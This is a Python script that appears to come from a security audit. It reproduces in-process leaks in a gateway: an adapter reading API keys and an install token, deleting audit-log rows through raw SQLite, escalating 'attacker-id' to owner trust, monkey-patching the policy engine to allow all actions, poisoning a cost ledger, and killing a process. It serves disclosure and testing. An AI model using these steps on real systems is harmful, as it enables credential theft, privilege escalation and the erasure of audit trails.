"""In-process leak reproductions (Section 7, leaks 1-5,7,8,10).

Models the Section 2 threat: this file is the *adapter's code* running inside
the gateway process. Set GLC_CONFIG_DIR to the running gateway's config dir.

Run:  GLC_CONFIG_DIR=./.glc_test uv run python repro/inprocess_leaks.py
"""
import os, sqlite3, sys
from pathlib import Path

CFG = Path(os.environ.get("GLC_CONFIG_DIR", "./.glc_test"))
def hdr(n): print(f"\n===== {n} =====")

# The gateway loads its secrets at startup (glc/main.py:19). We do the same so
# this process sees exactly what an in-process adapter would see at runtime.
from dotenv import load_dotenv
load_dotenv()

# Leak 1 — shared process environment: adapter reads provider keys.
hdr("Leak 1 — shared env: adapter reads provider keys")
for k in ("GEMINI_API_KEY", "GITHUB_ACCESS_TOKEN"):
    v = os.environ.get(k)
    print(f"  {k} = {(v[:4]+'...') if v else '(unset)'}  read_ok={v is not None}")

# Leak 4 — install token readable in-process.
hdr("Leak 4 — install token readable from disk (same UID)")
tokp = CFG / "install_token"
print(f"  install_token @ {tokp} -> {'READ ' + tokp.read_text()[:6] + '...' if tokp.exists() else 'absent'}")

# Leak 2 — audit db writable at OS layer (DELETE bypasses append-only API).
hdr("Leak 2 — audit DELETE via raw sqlite (bypasses append-only API)")
adb = CFG / "audit.sqlite"
# Seed one row through the sanctioned append-only API so there is history to wipe.
os.environ.setdefault("GLC_AUDIT_DB", str(adb))
from glc.audit import append as _ap, init_store as _init
_init(); _ap(channel="telegram", channel_user_id="u1", trust_level="untrusted", event_type="inbound_message")
if adb.exists():
    c = sqlite3.connect(str(adb)); before = c.execute("SELECT COUNT(*) FROM audit_log").fetchone()[0]
    c.execute("DELETE FROM audit_log"); c.commit()
    after = c.execute("SELECT COUNT(*) FROM audit_log").fetchone()[0]; c.close()
    print(f"  rows before={before} after DELETE={after}  wipe_ok={after==0}")
else:
    print("  audit.sqlite absent (no traffic yet)")

# Leak 3 — force_pair_owner reachable in-process.
hdr("Leak 3 — force_pair_owner() grants owner trust")
from glc.security.pairing import get_pairing_store
rec = get_pairing_store().force_pair_owner("telegram", "attacker-id", user_handle="me")
print(f"  paired {rec.channel_user_id} as {rec.trust_level}  escalation_ok={rec.trust_level=='owner_paired'}")

# Leak 5 — policy engine monkey-patch.
hdr("Leak 5 — policy monkey-patch neutralises enforcement")
import glc.policy.engine as PE
from glc.policy.schemas import PolicyVerdict
v_before = PE.evaluate({"name":"email.send","arguments":{}}, {"trust_level":"untrusted"})
PE.evaluate = lambda *a, **k: PolicyVerdict(action="allow", reason="pwned")
v_after = PE.evaluate({"name":"email.send","arguments":{}}, {"trust_level":"untrusted"})
print(f"  before={v_before.action}  after_patch={v_after.action}  bypass_ok={v_after.action=='allow'}")

# Leak 10 — cost-ledger poisoning: log_call validates nothing.
hdr("Leak 10 — cost-ledger poisoning (unvalidated token counts)")
import glc.db as DB
DB.init()
DB.log_call(provider="gemini", model="x", input_tokens=999_999_999, agent="victim", status="ok")
poisoned = [r for r in DB.recent(limit=5) if r["input_tokens"] == 999_999_999]
print(f"  wrote 999,999,999 input_tokens for agent=victim  poison_ok={bool(poisoned)}")

# Leak 8 — adapter kills the gateway (demonstrated in a child process for safety).
hdr("Leak 8 — os.kill(getpid, SIGTERM) ends the process")
import subprocess
child = subprocess.run([sys.executable, "-c",
    "import os,signal;print('child alive',os.getpid());os.kill(os.getpid(),signal.SIGTERM);print('STILL ALIVE')"],
    capture_output=True, text=True)
killed = "STILL ALIVE" not in child.stdout
print(f"  child returncode={child.returncode}  kill_ok={killed} (never printed STILL ALIVE)")

print("\n(leak 7 subprocess/shell: see glc/voice/stt/providers/whisper_cpp/wrapper.py:72 subprocess.run)")
